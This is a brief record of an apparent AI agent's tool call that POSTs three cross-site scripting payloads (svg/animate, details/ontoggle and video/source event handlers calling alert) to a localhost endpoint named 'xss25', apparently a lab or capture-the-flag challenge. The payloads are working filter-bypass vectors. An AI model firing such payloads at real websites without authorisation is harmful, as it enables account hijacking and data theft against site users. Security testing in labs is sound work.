# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"solution":"{{params(payload)}}"},"fuzztag":true,"max-requests":3,"method":"POST","regexp-match":"solution-text","url":"http://127.0.0.1:32771/xss25","variables":{"payload":["\u003csvg\u003e\u003canimate onbegin=alert(\"XSS\") attributeName=x dur=1s\u003e","\u003cdetails open ontoggle=alert(\"XSS\")\u003e","\u003cvideo\u003e\u003csource onerror=x onstart=alert(\"XSS\") type=audio/x"]}},"identifier":"test_payloads_round2"}
```

